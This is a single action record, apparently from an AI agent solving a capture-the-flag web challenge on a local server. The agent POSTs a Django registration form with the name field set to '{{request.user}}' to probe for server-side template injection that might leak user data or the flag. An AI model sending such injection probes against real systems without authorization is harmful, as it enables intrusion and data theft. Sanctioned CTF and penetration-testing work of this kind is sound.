# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试{{request.user}}属性是否泄露用户信息或flag

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~8s, 提交含{{request.user}}的step1表单并跟随重定向至step2获取session","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: csrftoken=NenlwSzTQ4ipwogk9g1uhH61t8L3vcvK","keyword":"csrfmiddlewaretoken","method":"POST","post-params":"csrfmiddlewaretoken=rbL0VSD2hFvjA6MQpGuJnqhPe5erWKER4fYbhA2LXzDyWkS0oMl3uXdGx3PkhMZr\u0026name={{request.user}}\u0026password=SecurePass123!","redirect-times":1,"regexp-match":"csrfmiddlewaretoken|sessionid","show-request":"yes","timeout":15,"url":"http://127.0.0.1:32790/accounts/register/step1/"},"human_readable_thought":"测试{{request.user}}属性是否泄露用户信息或flag","identifier":"ssti_request_user_attr_probe","next_movements":[{"id":"ssti_safe_attr_traverse","op":"doing"}]}
```

